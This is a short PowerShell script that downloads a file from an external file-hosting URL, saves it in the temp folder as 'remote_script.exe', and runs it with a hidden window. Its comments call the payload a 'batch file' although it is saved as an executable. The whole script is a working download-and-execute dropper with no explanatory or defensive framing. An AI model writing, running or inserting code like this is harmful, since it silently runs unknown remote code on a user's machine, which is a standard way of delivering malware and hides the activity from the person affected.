# Direct URL to the batch file
$batUrl = "https://file.garden/aa0iNxMyAyIrFx2B/switch"

# Temporary save location
$batPath = Join-Path $env:TEMP "remote_script.exe"

try {
    # Download the batch file
    Invoke-WebRequest -Uri $batUrl -OutFile $batPath -UseBasicParsing

    # Run the batch file hidden in the background
    Start-Process -FilePath $batPath -WindowStyle Hidden
}
catch {
    Write-Error "Failed to download or execute the batch file: $_"
}
